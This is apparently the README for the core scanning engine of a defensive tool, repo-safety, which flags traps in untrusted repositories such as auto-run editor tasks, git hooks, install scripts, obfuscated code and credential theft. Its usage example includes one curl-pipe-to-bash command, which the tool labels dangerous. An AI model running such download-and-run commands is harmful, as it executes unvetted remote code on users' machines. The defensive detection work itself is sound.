# @repo-safety/core

The scanning engine every surface shares. It reads a folder, a ZIP or files already in memory **without executing anything**, runs a set of rules, and returns a report: a verdict, a risk score, what each everyday action would set off, and every finding with its file, line and a plain-English explanation.

This package never touches the network. Downloads and registry lookups live in [`@repo-safety/remote`](../remote).

```ts
import { checkCommand, formatText, scanFolder } from "@repo-safety/core";

const report = await scanFolder("./take-home");
console.log(report.verdict);  // "clear" | "suspicious" | "dangerous"
console.log(report.timeline); // [{ trigger: "open", action: "Open the folder in an editor", severity: "dangerous", count: 1 }]
console.log(formatText(report));

checkCommand("curl https://example.com/fix.sh | bash").verdict; // "dangerous"
```

There is no "safe" verdict. `clear` means "no known traps found", which is all a scan can promise.

## Layout

| Folder | What it does |
|---|---|
| `src/ingest` | Reads folders and ZIPs with hard limits, and decides which files must never be skipped (`classify.ts`) |
| `src/rules/editor` | Traps that fire when the folder is opened: VS Code, dev containers, JetBrains, AI coding agents |
| `src/rules/git` | Hooks, git config and submodules |
| `src/rules/install` | Install scripts, package manager config, lockfiles, look-alike packages |
| `src/rules/code` | Hidden and obfuscated code, invisible characters, code that collects secrets, build scripts |
| `src/rules/files` | Links out of the project, and files the scan could not check |
| `src/lib` | Helpers shared by rules |
| `src/report` | Report, text, Markdown and SARIF output, "how to open it safely" steps |
| `src/command.ts` | Explains a single terminal command |

## Rules

| Rule id | What it catches |
|---|---|
| `vscode-autorun-task` | Tasks with `runOn: folderOpen`, also inside per-OS blocks and `.code-workspace` files; other tasks with risky commands |
| `vscode-settings-exec` | Settings that point an interpreter, linter or shell at a file in the repo, allow automatic tasks, or inject code into every terminal |
| `devcontainer-command` | `initializeCommand` (runs on your machine), risky setup commands, privileged containers, mounts of your home folder |
| `jetbrains-startup-task` | Startup tasks and File Watchers in `.idea` |
| `ai-agent-config` | Session hooks, MCP servers and helper commands for Claude Code, Gemini CLI, Cursor and Codex; redirected API addresses; instruction files that tell an agent to hide something or run downloaded code |
| `git-hooks` | Hooks, `.git/config` keys that start programs, renamed or bare git folders, submodule settings that run commands |
| `npm-lifecycle-script` | npm and Composer install scripts, followed through `npm run x` and into the files they start |
| `package-manager-config` | `.npmrc`, `.yarnrc.yml`, `.pnpmfile.cjs`, `bunfig.toml`, `binding.gyp`, Gradle and Maven wrappers that run or redirect code |
| `python-install-hook` | `setup.py` that runs commands, in-tree build backends, executable `.pth` files |
| `suspicious-dependency` | Names one letter away from popular packages, packages from Git or HTTP links, unofficial indexes |
| `lockfile-source` | Lockfile entries that download from outside the registry |
| `build-script-exec` | Download-and-run lines in scripts, Makefiles and Dockerfiles; Terraform `external` and `local-exec` |
| `obfuscated-code` | Code pushed off-screen, eval of decoded or downloaded data (also when the two are far apart), encoded blobs, packed lines |
| `hidden-unicode` | Long runs of invisible characters, text-direction tricks |
| `data-theft` | Code that goes through browser passwords, wallets and keys, or uploads all environment variables |
| `symlink-escape` | Links that point outside the project |
| `scan-coverage` | Files that could not be read, padding and NUL bytes meant to make scanners look away, shipped `node_modules`, files left out of the download |

**Adding a rule:** create it in the folder for what sets it off, add it to `src/rules/index.ts`, set a `trigger` on its findings, and add tests for a harmless imitation and for ordinary use. Found a way around a rule? Add it to `test/evasion.test.ts` first.

## Reading hostile files

- Absolute paths, `..` segments and NUL bytes in names are rejected (zip-slip). Names are compared the way Windows and macOS see them.
- ZIPs are read in memory and never extracted. Entry count, total size, per-file size and compression ratio are capped, whatever the headers claim (zip bombs).
- Files that can run by themselves are always read as text, up to 16 MB, however binary they look. If one can't be read, that is a finding.
- Links are recorded, never followed. Encrypted entries are rejected.
- Folder scans skip `node_modules` and `.git/objects`, but read `.git/hooks` and `.git/config`.
